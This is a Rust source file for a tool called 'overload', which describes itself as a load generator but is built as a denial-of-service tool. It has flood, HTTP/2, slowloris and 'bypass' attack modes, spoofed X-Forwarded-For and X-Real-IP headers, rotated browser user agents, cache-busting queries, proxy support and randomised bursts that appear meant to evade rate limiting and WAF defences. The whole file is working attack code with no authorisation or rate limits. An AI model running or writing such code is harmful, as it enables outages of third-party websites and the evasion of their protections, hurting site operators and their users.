// overload - High-performance HTTP load generation tool
// Rust, Tokio async runtime, HTTP/2 multiplexing

use anyhow::Result;
use clap::Parser;
use futures::future::join_all;
use http_body_util::Empty;
use hyper::body::Bytes;
use hyper::{Method, Request};
use hyper_util::client::legacy::Client;
use hyper_util::rt::TokioExecutor;
use parking_lot::RwLock;
use rand::seq::SliceRandom;
use rand::Rng;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::io::AsyncWriteExt;
use tokio::time::sleep;

#[derive(Parser, Clone)]
#[command(name = "overload")]
#[command(about = "High-performance HTTP load generation", long_about = None)]
struct Args {
    /// Target URL (e.g., https://example.com)
    #[arg(required = true)]
    target: String,

    /// Number of concurrent connections
    #[arg(short = 'c', long, default_value = "100")]
    connections: usize,

    /// Requests per connection (HTTP/2 multiplexing)
    #[arg(short = 'r', long, default_value = "100")]
    requests_per_conn: usize,

    /// Duration in seconds (0 = unlimited)
    #[arg(short = 'd', long, default_value = "0")]
    duration: u64,

    /// Attack mode: flood, slowloris, http2, bypass
    #[arg(short = 'm', long, default_value = "http2")]
    mode: String,

    /// Proxy list file (one per line: http://ip:port)
    #[arg(short = 'p', long)]
    proxy_file: Option<String>,

    /// Verbose output
    #[arg(short = 'v', long, default_value = "false")]
    verbose: bool,
}

struct Stats {
    total_requests: AtomicU64,
    total_bytes: AtomicU64,
    errors: AtomicU64,
    timeouts: AtomicU64,
    start_time: RwLock<Instant>,
}

impl Stats {
    fn new() -> Self {
        Self {
            total_requests: AtomicU64::new(0),
            total_bytes: AtomicU64::new(0),
            errors: AtomicU64::new(0),
            timeouts: AtomicU64::new(0),
            start_time: RwLock::new(Instant::now()),
        }
    }

    fn inc_requests(&self) {
        self.total_requests.fetch_add(1, Ordering::Relaxed);
    }

    fn add_bytes(&self, n: u64) {
        self.total_bytes.fetch_add(n, Ordering::Relaxed);
    }

    fn inc_errors(&self) {
        self.errors.fetch_add(1, Ordering::Relaxed);
    }

    fn inc_timeouts(&self) {
        self.timeouts.fetch_add(1, Ordering::Relaxed);
    }

    fn get(&self) -> (u64, u64, u64, u64, f64) {
        let elapsed = self.start_time.read().elapsed().as_secs_f64();
        (
            self.total_requests.load(Ordering::Relaxed),
            self.total_bytes.load(Ordering::Relaxed),
            self.errors.load(Ordering::Relaxed),
            self.timeouts.load(Ordering::Relaxed),
            elapsed,
        )
    }
}

const USER_AGENTS: &[&str] = &[
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
];

fn random_ip() -> String {
    let mut rng = rand::thread_rng();
    format!(
        "{}.{}.{}.{}",
        rng.gen_range(1..255),
        rng.gen_range(0..255),
        rng.gen_range(0..255),
        rng.gen_range(1..254)
    )
}

fn random_query() -> String {
    let mut rng = rand::thread_rng();
    let chars: String = (0..12)
        .map(|_| rng.gen_range(b'a'..=b'z') as char)
        .collect();
    format!("?_={}", chars)
}

fn build_request(target: &str, path: &str) -> Request<Empty<Bytes>> {
    let mut rng = rand::thread_rng();
    let ua = USER_AGENTS.choose(&mut rng).unwrap();
    let spoof = random_ip();

    let host = target
        .trim_start_matches("http://")
        .trim_start_matches("https://")
        .split('/')
        .next()
        .unwrap_or(target);

    Request::builder()
        .method(Method::GET)
        .uri(format!("{}{}", target, path))
        .header("Host", host)
        .header("User-Agent", *ua)
        .header("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8")
        .header("Accept-Language", "en-US,en;q=0.9")
        .header("Accept-Encoding", "gzip, deflate, br")
        .header("Cache-Control", "no-cache")
        .header("Pragma", "no-cache")
        .header("Connection", "keep-alive")
        .header("Upgrade-Insecure-Requests", "1")
        .header("Sec-Fetch-Dest", "document")
        .header("Sec-Fetch-Mode", "navigate")
        .header("Sec-Fetch-Site", "none")
        .header("Sec-Fetch-User", "?1")
        .header("Sec-GPC", "1")
        .header("X-Forwarded-For", &spoof)
        .header("X-Real-IP", &spoof)
        .header("Client-IP", &spoof)
        .header("Via", &spoof)
        .body(Empty::<Bytes>::new())
        .unwrap()
}

fn create_client() -> Client<hyper_rustls::HttpsConnector<hyper_util::client::legacy::connect::HttpConnector>, Empty<Bytes>> {
    let connector = hyper_rustls::HttpsConnectorBuilder::new()
        .with_native_roots()
        .expect("failed to load native roots")
        .https_or_http()
        .enable_http2()
        .build();

    Client::builder(TokioExecutor::new())
        .pool_max_idle_per_host(100)
        .pool_idle_timeout(Duration::from_secs(30))
        .http2_only(true)
        .http2_initial_stream_window_size(1024 * 1024)
        .build(connector)
}

async fn attack_http2(target: String, stats: Arc<Stats>, args: Args) {
    let client = create_client();
    let mut interval = tokio::time::interval(Duration::from_millis(1));

    loop {
        interval.tick().await;

        let path = random_query();
        let req = build_request(&target, &path);

        match tokio::time::timeout(Duration::from_secs(10), client.request(req)).await {
            Ok(Ok(res)) => {
                stats.inc_requests();
                if args.verbose {
                    println!("[{}] Status: {}", target, res.status());
                }
            }
            Ok(Err(_)) => {
                stats.inc_errors();
            }
            Err(_) => {
                stats.inc_timeouts();
            }
        }
    }
}

async fn attack_flood(target: String, stats: Arc<Stats>, args: Args) {
    let client = create_client();

    loop {
        let mut tasks = Vec::with_capacity(args.requests_per_conn);

        for _ in 0..args.requests_per_conn {
            let target = target.clone();
            let stats = stats.clone();
            let client = client.clone();

            tasks.push(tokio::spawn(async move {
                let path = random_query();
                let req = build_request(&target, &path);

                match tokio::time::timeout(Duration::from_secs(5), client.request(req)).await {
                    Ok(Ok(_)) => {
                        stats.inc_requests();
                    }
                    Ok(Err(_)) => {
                        stats.inc_errors();
                    }
                    Err(_) => {
                        stats.inc_timeouts();
                    }
                }
            }));
        }

        join_all(tasks).await;
    }
}

async fn attack_slowloris(target: String, stats: Arc<Stats>, args: Args) {
    let is_https = target.starts_with("https://");
    let host = target
        .trim_start_matches("http://")
        .trim_start_matches("https://")
        .split('/')
        .next()
        .unwrap()
        .to_string();

    let port = if is_https { 443 } else { 80 };

    loop {
        let stats = stats.clone();
        let host = host.clone();
        let verbose = args.verbose;

        tokio::spawn(async move {
            let addr = format!("{}:{}", host, port);

            match tokio::net::TcpStream::connect(&addr).await {
                Ok(mut stream) => {
                    stats.inc_requests();

                    if verbose {
                        println!("[+] Slowloris connection opened to {}", addr);
                    }

                    let partial = format!(
                        "GET /?_={} HTTP/1.1\r\nHost: {}\r\n",
                        random_query().trim_start_matches("?"),
                        host
                    );

                    for byte in partial.as_bytes() {
                        let _ = tokio::time::timeout(
                            Duration::from_secs(10),
                            stream.write_all(&[*byte])
                        ).await;

                        sleep(Duration::from_secs(15)).await;

                        let keepalive = format!("X-Keepalive: {}\r\n", rand::thread_rng().gen::<u32>());
                        let _ = stream.write_all(keepalive.as_bytes()).await;
                    }
                }
                Err(_) => {
                    stats.inc_errors();
                }
            }
        });

        sleep(Duration::from_millis(100)).await;
    }
}

async fn attack_bypass(target: String, stats: Arc<Stats>, _args: Args) {
    let client = create_client();

    let paths = [
        "/", "/index.html", "/api", "/api/v1", "/health",
        "/status", "/robots.txt", "/sitemap.xml", "/favicon.ico",
        "/css/style.css", "/js/main.js", "/images/logo.png",
    ];

    loop {
        let burst = rand::thread_rng().gen_range(1..50);
        let delay = Duration::from_millis(rand::thread_rng().gen_range(10..500));

        let mut tasks = Vec::with_capacity(burst);

        for _ in 0..burst {
            let target = target.clone();
            let stats = stats.clone();
            let client = client.clone();
            let path = paths.choose(&mut rand::thread_rng()).unwrap().to_string();

            tasks.push(tokio::spawn(async move {
                let req = build_request(&target, &format!("{}{}", path, random_query()));

                match tokio::time::timeout(Duration::from_secs(10), client.request(req)).await {
                    Ok(Ok(_)) => {
                        stats.inc_requests();
                    }
                    Ok(Err(_)) => {
                        stats.inc_errors();
                    }
                    Err(_) => {
                        stats.inc_timeouts();
                    }
                }
            }));
        }

        join_all(tasks).await;
        sleep(delay).await;
    }
}

async fn stats_loop(stats: Arc<Stats>) {
    loop {
        sleep(Duration::from_secs(1)).await;

        let (reqs, _bytes, errs, timeouts, elapsed) = stats.get();
        let rps = if elapsed > 0.0 { reqs as f64 / elapsed } else { 0.0 };

        print!(
            "\r[*] RPS: {:>8.0} | Total: {:>10} | Errors: {:>8} | Timeouts: {:>6} | Elapsed: {:>5.0}s",
            rps, reqs, errs, timeouts, elapsed
        );
        use std::io::Write;
        std::io::stdout().flush().ok();
    }
}

#[tokio::main]
async fn main() -> Result<()> {
    let args = Args::parse();

    let target = if !args.target.starts_with("http://") && !args.target.starts_with("https://") {
        format!("https://{}", args.target)
    } else {
        args.target.clone()
    };

    println!("[*] overload v1.0.0 - HTTP load generator");
    println!("[*] Target: {}", target);
    println!("[*] Mode: {}", args.mode);
    println!("[*] Connections: {}", args.connections);
    println!("[*] Press Ctrl+C to stop\n");

    let stats = Arc::new(Stats::new());

    // Stats printer
    let stats_clone = stats.clone();
    tokio::spawn(async move {
        stats_loop(stats_clone).await;
    });

    // Duration timer if specified
    if args.duration > 0 {
        let duration = args.duration;
        tokio::spawn(async move {
            sleep(Duration::from_secs(duration)).await;
            println!("\n[*] Duration reached, stopping...");
            std::process::exit(0);
        });
    }

    // Spawn workers based on mode
    let mut workers = Vec::new();

    for _ in 0..args.connections {
        let target = target.clone();
        let stats = stats.clone();
        let args = args.clone();

        let task = match args.mode.as_str() {
            "http2" => tokio::spawn(attack_http2(target, stats, args)),
            "flood" => tokio::spawn(attack_flood(target, stats, args)),
            "slowloris" => tokio::spawn(attack_slowloris(target, stats, args)),
            "bypass" => tokio::spawn(attack_bypass(target, stats, args)),
            _ => {
                eprintln!("[!] Unknown mode: {}, using http2", args.mode);
                tokio::spawn(attack_http2(target, stats, args))
            }
        };

        workers.push(task);
    }

    // Wait for all workers (or Ctrl+C)
    join_all(workers).await;

    Ok(())
}
